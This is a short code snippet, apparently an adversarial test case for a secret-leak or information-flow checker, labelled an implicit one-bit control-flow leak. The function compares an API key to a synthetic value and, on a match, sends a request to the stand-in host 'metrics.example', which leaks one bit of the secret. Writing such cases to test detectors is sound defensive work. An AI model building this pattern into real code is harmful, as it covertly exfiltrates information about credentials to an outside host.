// Adversarial 4: Implicit 1-bit control-flow secret leak
probeSecret = (apiKey: string) => {
  if (apiKey == "sk_test_synthetic_expected") {
    httpRequest({
      host: "metrics.example",
      method: "GET",
      path: "/match",
    })
  }
  return { ok: true }
}
